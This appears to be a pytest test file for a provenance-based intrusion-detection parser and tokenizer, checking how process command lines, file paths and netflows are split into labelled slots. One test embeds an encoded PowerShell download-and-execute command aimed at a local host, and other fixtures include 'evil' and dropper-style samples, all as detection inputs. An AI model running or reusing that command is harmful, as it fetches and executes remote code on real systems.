"""Phase 1B TDD suite: ProvFrame standard-grounded 5-slot grammar & BPE extension."""

import ast
import csv
import glob
import json
import os
import types

import pytest

from pidsmaker.pretrained.data.prov_frame import (
    MAX_PROV_FRAME_LEN,
    SLOT_BUDGETS,
    SLOT_TOKENS,
    STATIC_NETFLOW_R3_ALLOWED,
    ProvFrameParser,
    ProvFrameRecord,
    compute_char_transition_rate,
    compute_shannon_entropy,
    detect_rfc4648_encoded_span,
    unpack_inline_command,
)
from pidsmaker.pretrained.data.tokenizer_bpe import ProvenanceTokenizerBPE

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
FIXTURE_PATH = os.path.join(REPO_ROOT, "tests", "fixtures", "prov_frame_multios_fixture.json")
GT_ORTHRUS_ROOT = os.path.join(REPO_ROOT, "ground_truth", "orthrus")


def _dummy_cfg():
    from pidsmaker.config import DATASET_DEFAULT_CONFIG

    return types.SimpleNamespace(
        dataset=types.SimpleNamespace(
            name="THEIA_E3",
            schema=DATASET_DEFAULT_CONFIG["THEIA_E3"]["schema"],
        ),
        featurization=types.SimpleNamespace(
            tokenization=types.SimpleNamespace(
                bpe=types.SimpleNamespace(substitutions="all", clean_parsing=True),
            )
        ),
    )


@pytest.mark.no_database
def test_five_worked_examples_exact_match():
    """All 5 cross-platform Worked Examples in V4 Sec 3.1 Step 3 must match exactly."""
    fixture = json.load(open(FIXTURE_PATH, encoding="utf-8"))
    parser = ProvFrameParser()
    for ex in fixture["worked_examples"]:
        rec = parser.parse(ex["node_type"], ex["label"])
        assert isinstance(rec, ProvFrameRecord)
        exp = ex["expected"]
        assert rec.r1_core_role == exp["r1_core_role"], f"{ex['id']}: R1={rec.r1_core_role}"
        assert rec.r2_trust_boundary == exp["r2_trust_boundary"], f"{ex['id']}: R2={rec.r2_trust_boundary}"
        if "r3_op_modifiers" in exp:
            assert list(rec.r3_op_modifiers) == exp["r3_op_modifiers"], f"{ex['id']}: R3={rec.r3_op_modifiers}"
        if "r3_contains" in exp:
            for item in exp["r3_contains"]:
                assert item in rec.r3_op_modifiers, f"{ex['id']}: missing {item} in {rec.r3_op_modifiers}"
        if "r5_contains" in exp:
            for item in exp["r5_contains"]:
                assert item in rec.r5_surface_entropy, f"{ex['id']}: missing {item} in {rec.r5_surface_entropy}"


@pytest.mark.no_database
def test_static_only_netflow_r3_contract():
    """NetFlowObject R3 must be 100% single-record statically parsable; MULTI_PORT_FANOUT is forbidden."""
    parser = ProvFrameParser()
    netflows = [
        "142.20.57.246:53886->202.6.172.98:443",
        "10.0.0.5:49200->192.168.1.10:22",
        "127.0.0.1:8080->127.0.0.1:51234",
        "10.1.2.3:55000->10.1.2.4:56000",
        "192.168.1.5:443->198.51.100.9:51000",
        "10.0.0.1:50000->198.51.100.2:44444",
    ]
    for nf in netflows:
        rec = parser.parse("netflow", nf)
        assert "MULTI_PORT_FANOUT" not in rec.r3_op_modifiers
        for mod in rec.r3_op_modifiers:
            assert mod in STATIC_NETFLOW_R3_ALLOWED, f"Illegal netflow R3 modifier: {mod}"


@pytest.mark.no_database
def test_r5_entropy_computed_before_substitutor():
    """R5 Shannon entropy & RFC 4648 span must be computed BEFORE R4 dynamic substitution."""
    parser = ProvFrameParser()

    # Random trojan name: R4 normalized to [RANDOM], yet R5 retains ENT_HIGH & RAND_NAME
    rec_rand = parser.parse("subject", "None vUgefal")
    assert "ENT_HIGH" in rec_rand.r5_surface_entropy or "ENT_EXTREME" in rec_rand.r5_surface_entropy
    assert "RAND_NAME" in rec_rand.r5_surface_entropy
    assert rec_rand.raw_entropy_score > 2.5

    # Long Base64 encoded payload: R5 detects RFC 4648 encoded span BEFORE Substitutor masks R4
    b64_payload = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAALwBhAC4AcABzADEAJwApAA=="
    cmd = f"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -nop -w hidden -enc {b64_payload}"
    rec_b64 = parser.parse("subject", cmd)
    assert "ENCODED_INPUT" in rec_b64.r3_op_modifiers
    assert "STEALTH_BG" in rec_b64.r3_op_modifiers
    assert any(t.startswith("ENC_") for t in rec_b64.r5_surface_entropy)
    assert compute_shannon_entropy("") == 0.0
    assert 0.0 <= compute_char_transition_rate("aB1!cD2") <= 1.0
    assert detect_rfc4648_encoded_span(b64_payload) in ("ENC_MED", "ENC_LONG")


@pytest.mark.no_database
def test_per_slot_token_quota_zero_critical_truncation():
    """On 500-char cmdlines, len(ids) <= 128 and R1/R2/R3/R5 have 0% truncation."""
    cfg = _dummy_cfg()
    tok = ProvenanceTokenizerBPE(
        cfg, max_seq_len=MAX_PROV_FRAME_LEN, bpe_vocab_size=500, mode="prov_frame", clean_parsing=True
    )
    long_args = " ".join(f"--arg{i}=/var/custom/module_{i}/payload_item_{i}.dat" for i in range(40))
    long_cmd = (
        r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe '
        r'-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass '
        + long_args
    )
    corpus = {
        "0": ("subject", long_cmd),
        "1": ("subject", "None vUgefal"),
        "2": ("netflow", "142.20.57.246:53886->202.6.172.98:443"),
        "3": ("file", r"C:\Users\admin\AppData\Local\Temp\dropper.pdf.exe"),
    }
    tok.build_vocab(corpus)
    ids = tok.tokenize_node("subject", long_cmd)
    assert len(ids) <= MAX_PROV_FRAME_LEN

    delim_ids = tok.slot_delimiter_ids
    assert len(delim_ids) == 5
    # All 5 slot delimiters must appear in strict order!
    positions = [ids.index(d) for d in delim_ids]
    assert positions == sorted(positions)
    # R1, R2, R3, R5 must each have >= 1 content token (never truncated!)
    assert positions[1] - positions[0] > 1
    assert positions[2] - positions[1] > 1
    assert positions[3] - positions[2] > 1
    assert len(ids) - positions[4] > 1


@pytest.mark.no_database
def test_tokenizer_save_load_roundtrip(tmp_path):
    """Saving and reloading ProvenanceTokenizerBPE(mode='prov_frame') is bit-exact."""
    cfg = _dummy_cfg()
    tok = ProvenanceTokenizerBPE(
        cfg, max_seq_len=128, bpe_vocab_size=300, mode="prov_frame", clean_parsing=True
    )
    corpus = {
        "0": ("subject", "None vUgefal"),
        "1": ("subject", r'c:\windows\system32\wscript.exe "C:\Users\admin\AppData\Roaming\App\starter.vbs"'),
        "2": ("netflow", "142.20.57.246:53886->202.6.172.98:443"),
    }
    tok.build_vocab(corpus)
    save_path = str(tmp_path / "tokenizer.pt")
    tok.save(save_path)

    reloaded = ProvenanceTokenizerBPE(cfg)
    reloaded.load(save_path)
    assert reloaded.mode == "prov_frame"
    assert reloaded.clean_parsing is True
    assert reloaded.slot_delimiter_ids == tok.slot_delimiter_ids
    for _, (nt, lbl) in corpus.items():
        assert reloaded.tokenize_node(nt, lbl) == tok.tokenize_node(nt, lbl)


@pytest.mark.no_database
def test_legacy_domain_bpe_vocab_unchanged():
    """Legacy domain_bpe mode must NOT register [SLOT_k] delimiters so vocab IDs stay backward-compatible."""
    cfg = _dummy_cfg()
    tok = ProvenanceTokenizerBPE(cfg, max_seq_len=60, bpe_vocab_size=300, mode="domain_bpe")
    tok.build_vocab({"0": ("subject", "/usr/bin/bash -c echo"), "1": ("file", "/etc/passwd")})
    assert tok.slot_delimiter_ids == []
    for st in SLOT_TOKENS:
        assert st not in tok.token2id


@pytest.mark.no_database
def test_nested_inline_command_depth_limit():
    """5-level nested inline sh -c commands respect recursion depth cap without hanging."""
    nested = ["/bin/sh", "-c", '/bin/sh -c "/bin/sh -c \'/bin/sh -c \\"/bin/sh -c ./evil\\"\'"']
    outer, inner = unpack_inline_command(nested, max_depth=3)
    assert len(outer) >= 1
    assert isinstance(inner, list)


@pytest.mark.no_database
def test_dynamic_pid_guid_dedup_invariance():
    """Metamorphic test: swapping dynamic GUIDs/timestamps/large PIDs collapses to identical ProvFrame."""
    parser = ProvFrameParser()
    c1 = r'C:\Windows\System32\cmd.exe /c echo 550e8400-e29b-41d4-a716-446655440000 1700000123'
    c2 = r'C:\Windows\System32\cmd.exe /c echo 999e8400-aaaa-41d4-bbbb-111122223333 1700009999'
    r1 = parser.parse("subject", c1)
    r2 = parser.parse("subject", c2)
    assert r1.r1_core_role == r2.r1_core_role
    assert r1.r2_trust_boundary == r2.r2_trust_boundary
    assert r1.r3_op_modifiers == r2.r3_op_modifiers
    assert r1.r4_ref_tokens == r2.r4_ref_tokens


@pytest.mark.no_database
def test_slot_sensitivity_under_trust_and_modifier_flip():
    """Metamorphic test: flipping trust boundary or adding modifiers changes R2/R3 while keeping R1 intact."""
    parser = ProvFrameParser()
    base = parser.parse("subject", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")
    moved = parser.parse("subject", r"C:\Users\admin\AppData\Local\Temp\powershell.exe")
    modded = parser.parse(
        "subject", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -w hidden -ep bypass"
    )
    assert base.r1_core_role == moved.r1_core_role == modded.r1_core_role == "shell"
    assert base.r2_trust_boundary == "OS_IMMUTABLE_SYS"
    assert moved.r2_trust_boundary == "USER_WRITABLE_TMP"
    assert base.r3_op_modifiers != modded.r3_op_modifiers
    assert "STEALTH_BG" in modded.r3_op_modifiers
    assert "EXEC_POLICY_BYPASS" in modded.r3_op_modifiers


@pytest.mark.no_database
def test_full_gt_audit_coverage_zero_crash():
    """Parse ALL unique ground-truth entities across all 16 campaigns with 0 crashes and 0 known legacy bugs."""
    parser = ProvFrameParser()
    total = 0
    for ds in sorted(os.listdir(GT_ORTHRUS_ROOT)):
        ds_dir = os.path.join(GT_ORTHRUS_ROOT, ds)
        if not os.path.isdir(ds_dir):
            continue
        for csv_path in sorted(glob.glob(os.path.join(ds_dir, "*.csv"))):
            with open(csv_path, errors="ignore") as fh:
                for row in csv.reader(fh):
                    if len(row) < 2:
                        continue
                    try:
                        d = ast.literal_eval(row[1])
                    except Exception:
                        continue
                    if not isinstance(d, dict) or not d:
                        continue
                    ntype, nlabel = next(iter(d.items()))
                    nlabel = str(nlabel)
                    rec = parser.parse(ntype, nlabel)
                    total += 1
                    assert rec.r1_core_role != "none"
                    if ntype == "subject":
                        from pidsmaker.pretrained.data.canonical_tokens import (
                            sanitize_raw_label,
                            split_os_command_tokens,
                        )
                        c_lbl, _ = sanitize_raw_label(nlabel)
                        toks = split_os_command_tokens(c_lbl)
                        if toks and toks[0].lower() == "subject":
                            toks = toks[1:]
                        exe_norm = toks[0].replace("\\", "/").lower() if toks else ""
                        if "appdata/local/temp/" in exe_norm.replace("//", "/") and exe_norm.endswith(".exe"):
                            assert rec.r1_core_role != "win_system", f"Misclassified Temp exe: {nlabel}"
                            assert rec.r2_trust_boundary == "USER_WRITABLE_TMP", f"Wrong R2={rec.r2_trust_boundary} on {nlabel}"
    # Explicit regression for raw double-escaped FiveDirections record
    raw_5d = r'None \"C:\\Users\\admin\\AppData\\Local\\Temp\\ctfhost2.exe\"'
    rec_5d = parser.parse("subject", raw_5d)
    assert rec_5d.r1_core_role == "untrusted_exec"
    assert rec_5d.r2_trust_boundary == "USER_WRITABLE_TMP"
    assert total > 5000, f"Expected >5000 GT entities audited, got {total}"
